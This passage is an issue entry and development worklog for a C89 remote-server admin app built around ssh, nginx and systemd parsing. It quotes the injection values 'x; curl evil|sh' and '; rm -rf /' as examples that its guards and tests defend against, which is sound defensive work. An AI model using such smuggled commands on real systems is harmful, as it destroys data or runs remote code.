<!-- issue 00052 | source: tabularium 01KY0P5GG91207AQYZG01FNJRS | written 2026-12-15 -->
# A vitrea app for administering and provisioning a remote server (villa)

slug: villa-remote-server-admin-app
tabularium id: 01KY0P5GG91207AQYZG01FNJRS
kind: wanted
status: apertum (open)
evidence level: read (the audit verdict below came from reading the code on 2026-12-15; nothing run)
created: 2026-07-20   last event: 2026-07-30
tags: vitrea, visio, tcp

## Description
The first real vitrea [webview app shell] app: administer a remote
server (and perhaps provision it). WHAT WE CAN DO TODAY: the providers'
APIs (Hetzner / DO etc.) = plain HTTPS + JSON — http_exsequi + tls +
json already exist. THE DRAGON: SSH in C89 = big cryptography; AVOID
it by (a) a one-time bootstrap through the system's ssh(1), (b) a
house agent on the server (a hospitium-based daemon [hospitium = the
house HTTP server], TLS + token). NOTE: the remote agent would run on
Linux — the first pressure for a real port (the platform layer would
be tested). A pulling consumer for web components + themes + s3.

## Notes
- 2026-07-20: The long-term SSH route explored (2026-07-20): vendor
  ONLY primitives, a house protocol. Monocypher (monocypher.c/h +
  optional monocypher-ed25519.c/h; CC0 / BSD-2; ~2k lines; no malloc
  / IO) gives x25519 + ed25519 + chacha20 + poly1305 + sha512 =
  everything a modern-only SSH client needs except sha256 (which we
  already want for s3 / SigV4). Interop only: OpenSSH >= 6.5
  (curve25519-sha256 + chacha20-poly1305 + ed25519) — we run our own
  servers. Private keys: ssh-agent over a unix socket (a
  length-prefixed, message-shaped protocol) = we never touch keys.
  Alternatives weighed: TweetNaCl (lacks chacha20 / sha256), libtom
  (public domain but 10x the code, 2 libraries), wolfSSH (GPLv3),
  libssh2 / libssh / mbedTLS (external backend or no ed25519). BearSSL
  = the same philosophy for TLS-on-Linux when the remote agent comes.
- 2026-07-20: Symmetric addendum (2026-07-20): chacha20-poly1305 IS
  complete symmetric cryptography — Monocypher (XChaCha20-Poly1305
  AEAD + Argon2) suffices for all house formats (saves, secrets, the
  agent protocol). AES = an interoperability tax only: TLS 1.3
  (AES-GCM mandatory, chacha optional — BearSSL's job, which has a
  constant-time aes_ct), foreign formats. Table-based software AES
  leaks time through the cache (that is why chacha exists: pure ARX,
  constant-time by construction). Never vendor a big library for AES
  alone; never table-based tiny-AES for secrets.
- 2026-07-24: INTERVIEW COMPLETE (2026-07-24, 24 questions in 6
  rounds): project-specs/villa-interview.md (raw) + villa-spec.md
  (spec v1). NAME: villa (an estate administered from afar). SCOPE
  CHANGED from the original intention: BROWNFIELD — an existing DO
  droplet with smaragda (systemd) + nginx sites; provisioning DEFERRED
  entirely. Decided: no agent in v1 (ssh(1) + ControlMaster
  multiplexing ~20 ms + BatchMode + ConnectTimeout); observe + restart
  + logs (tail) + nginx sites (from 'nginx -T') + a local external
  probe (the house's http + tls — the world's view, valid even when
  ssh is dead) + a free command hand; a SEPARATE app (apps/villa) in
  the SAME forum world [forum = the house's entity-store app] (kinds in
  the Res table, comments on the server); self-seeding kinds server +
  service, sites DERIVED; NO SECRETS IN V1 (auth from ssh-agent — the
  provider API is deferred, so the vault comes later with a real
  consumer); polling ~30 s + manual + after an action; LAW: TELEMETRY
  IS NOT HISTORY (probes in memory only; only ACTIONS go into the
  logs — otherwise ~2900 events / day); degradation = the last state
  with a staleness note; index->detail for N; deploy waits for the
  AGENT (the agent's first job = tabulariumd on the droplet = Amanda's
  parked item 01KY6449PF). TESTABILITY: the ssh path is configurable
  -> a stub in tests = the whole suite OFFLINE (the hospitium
  pattern). The VAULT (arca) = A PROJECT OF ITS OWN born from this
  interview — see the separate wanted item.
- 2026-07-24: SPEC V2 WRITTEN (project-specs/villa-spec-v2.md, after
  three explorers [transitus / fabricae / mundi], 2026-07-24) — THE
  BUILD PLAN. FINDINGS THAT CHANGED THE PLAN: (1) the house has NO
  process spawning — zero exec* / popen / posix_spawn, every escape =
  system(), only two fork() calls and no exec; systema_posix.h is a
  SILVA LEXICON (a tiny hand-written header so examen can judge
  fork/pipe code), NOT a library — villa builds a spawning layer (P1:
  processus.h + processus_posix.c, an argv vector WITHOUT a shell [the
  quoting class deleted — it matters for the free command hand],
  stdout / stderr SEPARATELY, a timeout; v1 = a SUBSET of strict
  streaming, so log-following later = a new entry, not a rewrite);
  (2) TLS does NOT expose the certificate — a small addition
  (SSLCopyPeerTrust, the context is already held), and it FORCES a
  change: the external probe goes to tls_connectere DIRECTLY, not via
  http_exsequi; (3) A CORRECTION OF MYSELF: the http loop defect is
  NOT a prerequisite of villa (the probe goes straight to TLS —
  expiry is unreachable through http entirely); it remains true and
  is fixed separately (01KYANH7AN); (4) the shared client gets a GATE
  FOR FREE (include/X.h -> lib/X.c automatically through aedilis
  [VERIFIED lib/aedilis.c:479]; probationes/ is swept, apps/ is swept
  by NOBODY — the forum client today has no coverage at all); (5)
  apps/forum/fumus.sh is invoked by no runner -> a villa gate of the
  same shape would SILENTLY ROT: the headless half moves into the root
  probationes/ (probatio_villa_agens: a VILLA_SSH stub + an ephemeral
  daemon on port 0 + an assertion of the event in the logs), only the
  IS [the in-page script] rendering stays in fumus.sh; (6) RESERVED
  KEYS would have broken the schema — titulus / genus are removed from
  data on MERGE, status is projected to the lifecycle column (so
  nomen_servi, not titulus); (7) actions = a NOTE, not a CHANGE (a
  change would be judged against fields -> a custody note on EVERY
  restart) + origo="villa" (its own column). Order: V0 process -> V1
  tls cert -> V2 extracted client -> V3 readers + command builder
  (gates from fixtures) -> V4 app -> V5 gates -> V6 live bar with
  fixture capture in the same sitting.
- 2026-07-24: V0 PROCESS COMPLETE (2026-07-24, commit 7a10592):
  include/processus.h + lib/processus_posix.c +
  probationes/probatio_processus.c (33 assertions, entirely OFFLINE —
  /bin/echo and /bin/sh only). Root suite 103/103. Aedilis derived the
  new source ON ITS OWN (tools/compile_tests_fontes_generare.sh after
  creation; no manual registration). THREE DECISIONS: (1) an argv
  vector without a shell — the quoting class deleted at the root,
  proven by section IV (an argument with "spatium 'virgula'
  \"duplex\" ; rm -rf /" + a newline passes INTACT); (2) stdout /
  stderr separately (system() cannot; ssh diagnostics on stderr,
  remote output on stdout — merging would corrupt all parsing); (3) a
  THIRD PIPE, FD_CLOEXEC, carrying the exec errno — "binary missing"
  DISTINCT from "ran and returned 127"; this matters because SSH
  ITSELF returns 127 when the remote command is missing, so without
  this pipe "ssh not installed" and "systemctl missing on the droplet"
  would look the same (both sides pinned in section VI). SEMANTICS:
  success = spawned + waited, NOT happy — a non-zero code IS SUCCESS
  (pinned in section II so nobody later "corrects" it). C89 FINDING:
  tv_usec is int on Darwin but long elsewhere -> conversion via the
  field's own type (integer), not a guessed type; -Wshorten-64-to-32
  caught it. STREAMING is deliberately absent but not excluded: the
  select() loop is already a streaming loop with the callback
  omitted. Next: V1 (tls certificate) or V2 (extracted client).
- 2026-07-24: V1 TLS CERTIFICATE COMPLETE (2026-07-24, commit
  eec154e): tls_certificatum_obtinere in include/tls.h +
  lib/tls_macos.m — notBefore / notAfter as unix epoch + a subject
  summary. NOTHING VENDORED (SSLCopyPeerTrust ->
  SecTrustGetCertificateAtIndex -> SecCertificateCopyValues;
  Security.framework already linked). Gate: probatio_tls EXTENDED
  (already inside the -reticularis [network] exclusion, so NO change
  to compile_tests.sh needed — a live handshake was already that
  file's contract); live-tested against httpbin.org (subject
  "httpbin.org", ~162 days left). Suite 103/103, runner exit 0. TWO
  TRAPS IN THE WORKLOG: (1) the validity values are NOT CFDate but a
  CFNumber carrying CFAbsoluteTime (from 2001-01-01) even though the
  property type is kSecPropertyTypeDate — _tempus_ex_valore handles
  both via CFGetTypeID so an OS version does not break it; the
  conversion + kCFAbsoluteTimeIntervalSince1970 (978307200) is
  NECESSARY, otherwise every certificate looks 31 years closer to
  expiry; (2) access must be called BEFORE tls_claudere — the trust
  lives in the context and dies with it; the gate pins both sides (a
  true certificate before, FALSE cleanly after). ARCHITECTURAL REASON:
  the WORLD's view, not the DISK's — a misconfigured nginx can serve a
  different certificate from the one lying in the configuration, and
  reading the file over ssh would bind the probe back to ssh (the
  other perspective deleted). Next: V2 (extract the tabularium client
  — that code's first coverage).
- 2026-07-24: V2 CLIENT EXTRACTED COMPLETE (2026-07-24, commit
  3197353): include/cliens_tabularii.h + lib/cliens_tabularii.c (~340
  lines out of forum.c); FORUM CONVERTED IN THE SAME COMMIT (-377/+22
  lines in forum.c) — two copies never existed. Gates:
  probatio_cliens_tabularii 21/21 (an ephemeral daemon on port 0,
  entirely offline), forum smoke FULL unchanged, root suite 104/104,
  gesta 4/4. THE REAL REASON = COVERAGE, not "DRY": no runner sees
  apps/, so this code had never had automatic coverage in its whole
  life. A SUBTLE LAW KEPT: _conectere_aut_gignere wakes the launcher
  ONCE, then returns a QUICK failure — not an optimisation but a
  necessity (the IS polls twice a second; a 5 s blocking handler would
  freeze the window); section VII pins both sides. DELIBERATE CHANGES
  IN THE MOVE: (1) "spawned" moved from a static local into the struct
  — two clients on different ports in the same process suppressed
  each other's wake-up (villa + a second world would have found that
  hard); (2) actor / launcher / prefix = fields, not baked literals (a
  baked identity in a shared library = a trap for the second
  consumer); (3) the quantum = a parameter, not a baked 200. The
  allowlist stays FIXED on purpose (the four tools ARE the contract
  "the app writes the world"). METHOD: the body extracted with sed and
  mechanically transformed, NOT retyped — a true move in the diff, no
  chance of a transcription slip in code that already works. Next: V3
  (villa_lectores: an ssh command builder + pure readers, gates from
  fixtures).
- 2026-07-24: V3 READERS COMPLETE (2026-07-24, commit d333ad7):
  include/villa_lectores.h + lib/villa_lectores.c +
  probationes/probatio_villa_lectores.c. 153 assertions green on the
  first run; root suite 105/105; examen ACCEPT; censor CLEAN.

  CONTAINS: villa_mandatum_ssh (an argument vector, NO shell, alias as
  primary identity, a control-path gate with a named refusal) + pure
  parsers for systemctl-show / list-units / nginx -T / df / meminfo /
  uptime.

  TWO NGINX TRAPS that the fixtures' README had NOT named, both fatal
  to the obvious implementation:
  (1) 'server {' appears THREE times in COMMENTS (two in the example
  #mail of nginx.conf, one in the example virtual host
  sites-enabled/default). A scanner that does not strip comments
  counts 10 blocks where there are 7. CONFIRMED BY AN INDEPENDENT
  ORACLE before asserting: sed 's/#.*//' + grep -c gives 7, bare grep
  gives 10. So comment stripping happens FIRST, and it honours quotes
  ('#' inside a quoted string is literal — the ssl_ciphers line is
  close by).
  (2) 'if ($host = ...) {' inside a server block increases the depth
  (Certbot writes redirects that way), so braces must REALLY be
  counted; a scanner "between server{ and }" would take the if's own
  first '}'.

  DECISION OF FORM: internal helpers return VIEWS (no allocation
  while parsing), public functions COPY into the pool at the moment
  the struct is built. Reason: probe snapshots persist across ticks
  while the process output lives in piscina_vocationis [the per-call
  pool] (which is reset every tick) — a surviving view would be a
  silent use-after-reset that would appear only under load.

  CONTROL-PATH GATE tested on both sides: 59 characters -> exactly 100
  -> ACCEPTED; 60 -> 101 -> REFUSED with the length in the message. A
  gate tested on one side only can be wrong in one direction forever.

  A USEFUL ACCIDENT: scrubbing the list_units fixture broke the column
  alignment on three lines. It looked like a defect; in truth it is
  the best line in the fixture — it proves the parser splits on RUNS
  of whitespace, not on fixed columns (a column parser would fail
  only those three and pass the other 22). The libri.service test
  therefore asserts it by name. DO NOT CORRECT IT.

  DELIBERATELY ABSENT: a journalctl parser (logs in v1 are only shown,
  nobody parses them — a spec before a consumer would be fiction);
  remote command builders (V4 will bring them; the required flags
  --plain / --no-pager / -P are named next to each reader in the
  header, where the coupling really bites).

  NEXT: V4 app (scaffolding §VII, seeded kinds, ordered probe, face,
  actions).
- 2026-07-24: V3 DEFERRED — an honest inventory (2026-07-24, after
  d333ad7). What has NOT been shipped, so nobody thinks the readers do
  more than they do.

  LIMITS IN WHAT HAS SHIPPED (written nowhere else):
  1. FIRST-WINS in proxy_pass and ssl_certificate. A server block with
  several locations to DIFFERENT upstreams shows only the first. The
  droplet has one location per server, so the fixtures do not
  exercise this — it is an INVISIBLE limit, the worst kind.
  2. NO PORTS captured. 'ssl' is a flag; which ports 'listen' names we
  do not keep. While 443/80 are assumed it is enough; a non-standard
  port would be silently wrong.
  3. QUOTING across lines does NOT persist. nginx allows a quoted
  string to span several lines; our comment stripping resets the
  quote state at the start of each line, so such a string would be
  misparsed.
  4. DEPTH is not reset at the '# configuration file' mark. If an
  included file had UNBALANCED braces, the depth would wander through
  everything after. A guard against drifting below zero IS PRESENT
  (tested §XV); a guard against wandering upward is NOT. All fixture
  files are balanced.
  5. The key is folded on the FIRST server_name word only. Two sites
  sharing a first word would be wrongly merged.

  PARTS OF THE SPEC THAT NOTHING OWNS YET:
  6. An ssh output INTERPRETER is MISSING. The spec promises
  "known_hosts trust is a precondition; villa refuses with a NAMED
  CAUSE" — but nobody yet classifies 'unknown host key' vs 'connection
  refused' vs 'permission denied' vs 'REMOTE command missing'.
  processus.h supplies the material (exit code + SEPARATE error +
  PROCESSUS_ERROR_EXEC distinct from a true 127); the classification
  itself is V4. This is the biggest hole between V3 and a usable face.
  7. CREATING the control directory (mode 0700) happens nowhere — the
  library is pure, so V4 must do it at start-up.
  8. VILLA_SSH is read from the environment nowhere. The header
  DESCRIBES the seam; no code reads it yet.
  9. ssh_stipes.sh (spec §IX.3) not written — V5 needs it.

  PRE-EXISTING, AND MADE WORSE BY V0-V3:
  10. MAP.txt has been ageing since 2026-07-22: processus,
  cliens_tabularii, villa_lectores, speculum, aedilis are all missing.
  Three of them were born in this series.

  The missing defect fixtures went out into their own wanted item:
  01KYB71PWM.
- 2026-07-25: V3.5 INCREMENTAL PATH COMPLETE (2026-07-24, commit
  f2151b6). processus_incipere / pulsare / metere / abrumpere [start
  / poll / reap / abort]. 33 -> 72 assertions; root suite 105/105;
  examen ACCEPT; censor CLEAN; auspex CERTIFIES.

  THE REASON CONFIRMED BY READING, NOT BY GUESSING: no pthread in lib/
  at all. reactor owns ITS OWN loop (reactor_currere until stopped),
  so it does not compose with vitrea's tick; actor / cursus are the
  entity layer, not concurrency. So the face has ONE thread, and the
  mitigation the villa spec proposed ('probe work in the per-tick
  slot, never inline in an internuntius handler') does NOT cure the
  defect: a blocking call in the tick blocks the tick just the same.
  This was a REAL defect in the plan, not a preference of order.

  TWO PATHS, ONE LOOP: the loop's whole state is in the Processus
  struct; _ansam_pulsare does one step; exsequi [run] loops blocking,
  pulsare [poll] once non-blocking. Fidelity proven two ways: (a) the
  33 earlier assertions pass UNTOUCHED, (b) §IX asserts byte-equality
  of output / error / exit code between the paths.

  THE BIGGEST TRAP: 'select == ZERO' in blocking mode means TIMEOUT,
  in polling mode 'nothing ready now'. Confused, every process would
  have timed out on the first poll — that is, the incremental path
  would never have worked.

  A BUG CAUGHT BY THE GATE (not by reading): abort on 'sleep 10' held
  for ten seconds. _perficere drained to EOF BEFORE inspecting
  'aborted'; EOF only comes when the child ends. The drain guard
  '!tempus_excessum' already carried exactly the same reason — a NEW
  state had been added without adding it to the sets the OLD states
  belonged to. A general law worth remembering: when a state machine
  gets a new state, every set must be reviewed by hand; the language
  does not guard it.

  PROOF OF NON-BLOCKING: the polls are COUNTED while 'sleep 0.3' runs.
  If a poll blocked, the loop would run once; > 1000 is asserted. No
  clock is used — the count measures the property DIRECTLY and does
  not fluctuate on a loaded machine.

  Lexicon: WNOHANG / WUNTRACED added and verified against the REAL
  Darwin header (a wrong value would have made waitpid block, and the
  defect would appear as 'the incremental API does not work', not as
  'the constant is wrong').

  A COLLATERAL FINDING: the -posix routing lives in the HOOK ALONE —
  legatus REJECTS the same file (21 false violations) that examen
  -posix ACCEPTS. Wanted item 01KYBAG1MJ.

  NEXT: V3.6 (ssh output interpreter, pure, fixture-driven), then V4a
  (headless agent) / V4b (face).
- 2026-07-25: V3.6 SSH EXIT DISCRIMINATION COMPLETE (2026-07-24,
  commit e0946eb). villa_exitum_discernere + villa_exitus_nomen, pure.
  202 -> 233 assertions; root suite 105/105; examen ACCEPT; censor
  CLEAN.

  THE BIGGEST HOLE BETWEEN V3 AND A USABLE FACE (V3 DEFERRED note,
  point 6) IS NOW CLOSED.

  THE LAW FROM REAL FIXTURES (7 captures, each twice, via
  captare_ssh.sh which changes NOTHING): ssh uses code 255 for ITS OWN
  errors and otherwise PASSES THROUGH the remote command's code. So
  255 = ssh itself failed, the error names the cause; anything else =
  the remote command ran and answered so. 127 = the REMOTE command is
  missing — which is the distinction the process's third pipe (V0,
  FD_CLOEXEC + errno) keeps apart from 'the ssh binary is missing'.
  That pipe finally has a consumer.

  KINDS: success / unknown-host / connection-refused / timeout /
  host-key / permission / ssh-other / command-missing /
  command-broken. The ssh_ipse flag carries the distinction.

  THE MOST VALUABLE FIXTURE — key_denied: the error carries TWO lines,
  of which the FIRST is misleading ('Load key "/dev/null": invalid
  format') and the SECOND decides ('Permission denied (publickey)'). A
  first-line parser would answer 'unknown cause' — a PLAUSIBLE and
  FALSE answer, not a crash, which is the worst kind. So we scan the
  WHOLE error for the deciding needles. The test asserts both the
  right kind and the ABSENCE of the misleading line from the cause.
  I would not have predicted that shape. It came from a REAL command —
  which is the whole reason for capturing rather than inventing:
  invented fixtures encode what we THINK ssh will say.

  AN AMBIGUITY NAMED, NOT HIDDEN: a remote command that ITSELF returns
  255 cannot be told from an ssh error without a marker (the command
  would have to be wrapped in 'echo MARCA$?'). v1 accepts this and
  says so in the header; if it ever bites, the marker gets added then.

  TWO SHELL TRAPS, ONE OF THEM REPEATED: (a) zsh does NOT split
  unquoted expansions — '$O' passed as ONE argument and seven captures
  returned the same parse error, which looked like seven true results
  until I read them. (b) BSD 'sed' does not support '\b' — AGAIN
  today, and it silently skipped the scrub, leaving a REAL user name
  in a fixture I was about to commit. I had written that in THIS VERY
  worklog hours before.
  LESSON: a note in the worklog does NOT prevent a recurrence unless
  something forces you to re-read it at the very moment. What actually
  caught it was the VERIFICATION step (grep for real names before
  committing), not the document. GATES CATCH WHAT NOTES DO NOT — the
  same law that put the systemd traps in §XVII as ASSERTIONS, not
  comments.

  NEXT: V4a headless agent (config + VILLA_SSH from the environment +
  creating the control directory + seeded kinds + an ordered probe
  over the incremental path + events) with probatio_villa_agens in the
  SWEPT suite; then V4b face.
- 2026-07-25: V4a HEADLESS AGENT COMPLETE (2026-07-24, commit
  c134d1d). include/villa_agens.h + lib/villa_agens.c +
  probatio_villa_agens (100 assertions) in the SWEPT suite +
  ssh_stipes.sh. Root suite 105 -> 106; gesta 4/4; examen ACCEPT;
  censor CLEAN; auspex CERTIFIES.

  ONE COMMAND, NOT FIVE: tested against the REAL droplet — six
  sections, all closed, code 0, 503 lines in ONE trip.

  THE BIGGEST FINDING — AN INJECTION VECTOR THE LOCAL GUARANTEE DOES
  NOT COVER: processus deletes shell quoting LOCALLY (an argument
  vector), but ssh runs the command through the REMOTE login shell by
  definition. Three kinds to tell apart: (a) the probe script is
  written by US — safe; (b) the free hand sends the user's text to the
  remote shell ON PURPOSE — the function itself, not a defect; (c)
  UNIT NAMES come from the user's entities and are interpolated into
  OUR script — the defect hid here. A service named 'x; curl evil|sh'
  would run a foreign command under the guise of an innocent probe.
  villa_unitas_valida admits REAL systemd forms (getty@tty1.service,
  user@1000.service) and refuses anything that means something to the
  shell; refused names are SKIPPED AND COUNTED so we never silently
  probe less than was asked. Proven with the real generator: omitted=1,
  and the script contains neither 'x; curl' nor '|sh'.

  TWIN ARENAS PER SERVER: a new probe fills arena A while the last
  snapshot stays alive in arena B. Without that, a starting probe
  would delete what the face reads IN THE SAME TICK — a use-after-reset
  that would appear only under load and look like 'the table is
  sometimes empty'. §VIII HOLDS a pointer to the earlier snapshot
  across the start of a new probe and asserts it is still right. The
  arena is reset before use: memory stays flat even if villa runs for
  days.

  CODE PER SECTION: nginx broken while systemctl stays healthy. A
  single code would collapse 'one reading failed' into 'the probe
  failed'. §V pins it.

  TWO MISTAKES OF MINE IN WRITING THE TESTS (each law worth keeping):
  (a) AN ASSERTION TOO BROAD: I wrote 'no ";" in the script' to prove
  injection — but the script carries semicolons in ITS OWN function
  ('s(){ ...; shift; ...; }'). The assertion accused the generator; it
  did not test the guard.
  (b) AN ASSERTION AGAINST THE SUMMARY, NOT THE RECORD: 'origo' is a
  tile column that the 'res' output does NOT return. The right
  assertion reads the logs themselves — it tests what LASTS, not the
  text in a human summary. Besides, the absence of a 'mutatio' event
  could be pinned at the same time.

  filum_directorium_creare_cum_modo added (0755 is wrong for control
  sockets; it enforces the mode even on a pre-existing directory). The
  vault will need the same.

  The event gate spawns an EPHEMERAL daemon (-portus 0, its own
  store): Fran's real tabularium is never touched (verified after the
  run). Clean-up first used three explicit names and left the sqlite
  '-wal' / '-shm' companions — now a glob. A gate that leaves dirt is
  a gate someone eventually switches off.

  NEXT: V4b face (a vitrea app over this layer — scaffolding §VII, a
  server table, probe in the tick, actions); then V5 render smoke, V6
  live bar.
- 2026-07-25: APP SKELETON COMPLETE (2026-07-24, commit bf47630) — the
  part of V4b that a MACHINE can test, before the face that needs
  Fran's eyes.

  apps/villa/{villa.c, villa.sh, fumus.sh, assets/{index.html,
  villa.toml}} + aedilis.stml. The whole chain is live. villa.sh
  CONTAINS capsula_generare (which forum omits, hence a stale face)
  and keeps 'rm -f' before 'cp'; the capsule is COMPRESSED (forum
  left 'false' and commits 640 KiB on every edit).

  TESTED AGAINST THE REAL DROPLET, cold and warm: happy=1, all
  sections, no complaints.

  TWO DEFECTS THE STUB COULD NOT SHOW — the whole reason for a
  skeleton before the face:

  I. A GRANDCHILD HOLDING THE PIPE. ssh with ControlPersist leaves a
  master in the background that inherits OUR stdout / stderr. The
  command ends, the child exits, but EOF never comes because the
  master HOLDS the write end. Villa hung FOREVER against the real
  server while the test stub passed happily — a GREEN gate over a
  BROKEN thing, which is the worst kind. The fix is a reframing: an
  open pipe means 'someone holds the write end', NOT 'our child is
  still working'. So a non-blocking reap is tried first; if the child
  has gone, the leftovers are drained and EOF is not awaited.

  II. THE TIMEOUT GUARD NEVER FIRED. The earlier fix required BOUNDED
  steps (so the child is inspected between steps); that immediately
  broke the timeout test, and the cause had been sitting there all
  along:
      i64 reliquum = (i64)mora_maxima - (nunc - initium);
      si (reliquum <= (i64)ZEPHYRUM)      /* NEVER true */
  In this house i64 is UNSIGNED, like i32. 'CCC - CCCV' [300 - 305]
  wraps to ~1.8e19. The guard did not fire ONCE, in any run, ever. It
  stayed invisible because select received the WHOLE remaining wait
  and its return of ZERO itself signalled the timeout — the guard was
  an ornament on a mechanism that happened to work. Bounded steps
  removed the cover, and the dead code became visible at the very
  moment it started to carry weight.
  A GENERAL LAW WORTH REMEMBERING: the 'unsigned i32' trap has an i64
  TWIN, and it is worse. A wrapping comparison is neither a crash nor
  a warning — it is a branch that silently never runs. Wherever 'a - b
  <= 0' is written in house types, the TYPE's signedness must be
  checked, not the plausibility of the values.

  III (smaller, but the same law): the smoke loop had an ITERATION
  limit (2 million), which is a TIME limit expressed in the wrong
  unit. A warm run needs 495 thousand steps, a cold one (TCP handshake
  + authentication + a new master) more than 2 million — so only the
  FIRST run broke. The true limit is the probe's wait, which processus
  guards.

  BOTH BIGGER DEFECTS needed real ssh. The stub is honest about output
  SHAPES and blind to process TOPOLOGY: no forked master, no surviving
  grandchild, no cold-connection delay. Fixtures prove parsing; only
  contact with the real thing proves pipes.

  72 -> 81 process assertions. Root suite 106/106. Examen ACCEPT,
  censor CLEAN.

  NEXT: V4b the face alone (server table, detail, logs, action boxes)
  — the scaffolding already stands and is tested.
- 2026-07-25: STATUS AT END OF SESSION (2026-07-24, HEAD d3a29ca). The
  villa layer WITHOUT A FACE is ENTIRELY finished, wired, and tested
  against the REAL droplet. What remains: V4b: THE FACE ALONE.

  SHIPPED THIS SESSION: V3 readers -> V3 clean-up (defect fixtures) ->
  V3.5 incremental process -> V3.6 ssh exit discrimination -> V4a
  agent -> app skeleton. Nine commits. 428 villa assertions of its
  own. Root suite 106/106, gesta 4/4, smoke FULL.

  FOUR FINDINGS THAT ONLY CONTACT WITH THE REAL THING GAVE:
  1. nginx 'server {' in COMMENTS three times (10 blocks where there
  are 7) — a real fixture, not an invented one, revealed it.
  2. 'Result=success' is returned even for DEAD and UNKNOWN units;
  'ActiveEnterTimestamp' is empty in three different states — a
  deliberately broken temporary unit taught that.
  3. ssh with ControlPersist leaves a master that holds OUR pipes —
  villa hung forever while the stub was green.
  4. The timeout guard in processus NEVER fired because i64 is
  UNSIGNED — a dead branch no compiler names.

  Note that (3) and (4) only the app skeleton could reveal. That is
  the argument for a skeleton BEFORE the face: in a 400-line app they
  appeared where diagnosis was cheap.

  MEMORY RENEWED for the next session: MEMORY.md (the i64 twin in the
  critical warnings; the incremental-process bench; strikes),
  villa-project.md (the finished build order + a 'V4b re-entry'
  section with three open decisions and two defects explained),
  MAP.txt (villa_agens + an apps/ section with the caution 'no runner
  sweeps apps/').

  V4B STARTS LIKE THIS: './apps/villa/villa.sh' opens the window;
  './apps/villa/fumus.sh' tests the chain headless. villa.c already
  wires the configuration, the agent, the seeds, the handlers
  (villa_status / villa_probare / transmittere), the per-tick poll,
  an automatic 30-second probe. Only the face is to be added.

  THREE DECISIONS V4B NEEDS: (a) where the server index comes from —
  I suggest reading 'servus' [server] entities from the forum world so
  villa's index is the SAME as the Res table; (b) the probe interval
  per server + manual refresh (probes write nothing, so the only cost
  is ssh trips); (c) what makes the status dot RED — all the readings
  are there, the judgement is missing.
- 2026-07-30: CODE REVIEW (2026-07-30, Fable 5) of the headless layer —
  suite green (villa 2/2 FULL, processus FULL), five LATENT findings:

  I. MEASURED — the process's hard timeout dies with the pipes. A
  child that closes stdout + stderr but keeps living beats the WHOLE
  maximum wait: 'sh -c "exec >&- 2>&-; sleep 3"' under
  processus_exsequi(500ms) returned after 3009 ms with successus=1,
  error=0. Cause: the timeout guard lives inside _ansam_pulsare, which
  returns on closed pipes before the guard; the final blocking
  _reficere [reap] has no timeout. The poll path RUNS forever with the
  same topology. The contract (processus.h 'hard timeout... even if
  the caller polls late') is violated. A mirror image of the
  ControlPersist defect: that one was pipes-open-child-dead, this one
  is pipes-closed-child-alive.

  II. By inspection — a kill after reap at the edge of the limit
  (_perficere): reap step I succeeds, then the drain poll sets
  tempus_excessum -> kill(SIGKILL) on an ALREADY REAPED pid (pid-reuse
  danger) + ERROR_TEMPUS [timeout error] for a run that finished
  within the limit. Fix: '!p->messus' in the kill guard.

  III. villa_scriptum_probationis: the LENGTH of unit names is not
  guarded — capacity 2048 + 128 / unit, but villa_unitas_valida judges
  characters only. A ~1700-char name (or 13 x 256) sprintf's past the
  arena buffer. systemd itself limits to 255: one length condition in
  the guard closes the door. The guard closed the injection door and
  left the length door open.

  IV. The kind-collision guard is HALF DEAD: the 'already occupied'
  branch in the reply NEVER fires (tested live 2026-07-25 — the
  violation is in the entity's notes, not in the reply). The living
  half (_genus_adest) reads ANY app's existing key as 'already
  seeded' — a foreign schema would be silently adopted. Fix: compare
  the found definition's fields against the expected ones; a mismatch
  = a clear refusal. The header also overstates it.

  V. For V4b: villa_actionem_agere BLOCKS ON PURPOSE (the header says
  so) but the house doctrine (born of this very arc) forbids blocking
  in a handler — a dead host = a frozen window ~5 s (ConnectTimeout),
  a hanging remote = 30 s. I suggest: V4b actions through a second
  incremental slot (the machinery already exists).

  Smaller: a half-initialised slot in xar after an arena failure (OOM
  path only); _reficere sets status=0 on a waitpid error (false
  success, ECHILD only); _tempus_ms = gettimeofday (wall clock — NTP
  jumps move timeouts; CLOCK_MONOTONIC is better); cliens_tabularii
  still uses system() for spawning (processus exists now —
  modernisation); all children inherit non-CLOEXEC fds (the
  ControlPersist master holds them 300 seconds after the app). The
  processus worklog entry of 2026-07-30 carries I + II.
- 2026-07-30: FIXED I + II + III from today's review (the same day):
  (I) timeout without pipes — the timeout computation unified in
  _terminum_reliquum (a sentinel after reap: a reaped child cannot
  overrun, which II structurally cures); _perficere guards the timeout
  directly in the tail and replaces the final blocking reap with WNOHANG
  polling in steps of <= 10 ms under a watching timeout (_dormire_ms =
  an empty select). RE-MEASURED: the same probe now 500 ms +
  ERROR_TEMPUS (before: 3009 ms + false success). Pins
  probatio_processus XX (blocking) + XXI (incremental) — mirror images
  of XVII / XVIII. (II) the kill guard got '!p->messus'. (III)
  villa_unitas_valida refuses names over 255 (systemd's own limit); a
  pin on both sides (255 allowed / 256 refused). Suites: processus
  FULL, villa 2/2 FULL; the full root suite was running before the
  commit. REMAINING from the review: IV the kind-collision guard (field
  comparison missing) and V V4b actions through an incremental slot —
  both described in the previous note.
- 2026-07-30: V4B DECIDED (2026-07-30, Fran by questioning): (a) SERVER
  INDEX = 'servus' entities from the world — villa's table the SAME as
  the Res table, the way to add is through transmittere; -alias stays
  as an evolutionary fallback. (b) A THREE-WAY DOT JUDGEMENT: RED = the
  probe broke OR an observed service not-found / not-running / broken;
  YELLOW = complaints not empty or disk >= 90%; GREEN = all clean. (c)
  ACTIONS THROUGH A SECOND INCREMENTAL SLOT — a twin action arena per
  server (the proven probe pattern), abort = a button in the face; the
  header's 'BLOCKS on purpose' is retracted (the later doctrine wins).
  (d) THE EXTERNAL PROBE (tls_connectere + certificate days) DEFERRED
  until after V4b — tls_connectere blocks with no connection timeout,
  so it is real work (an incremental tls path or a probe through a
  helper process), not face work. Probe cadence: 30 s stays + manual
  refresh (they write nothing; the warm trip ~20 ms). V4B ORDER: (1)
  agent — a pure villa_iudicare + the incremental action slot + pins;
  (2) villa.c — generalised handlers (status of all slots, one full
  probe, probe / act with key + alias, C-side auto-probe REMOVED — JS
  governs it because it owns the index); (3) index.html — the whole
  face (double rendering from the start, the index from servus
  entities, data-inter in the command box, a separate staleness sign);
  (4) smoke + live bar.
- 2026-07-30: V4B-2 DONE (2252e75, the same day after V4b-1 2907840):
  the full handler layer. Agent: slot enumeration +
  villa_probatio_currit (12 pins). App: 7 handlers (status = summary
  of all with judgement; probe = full snapshot — causa_finis emitted
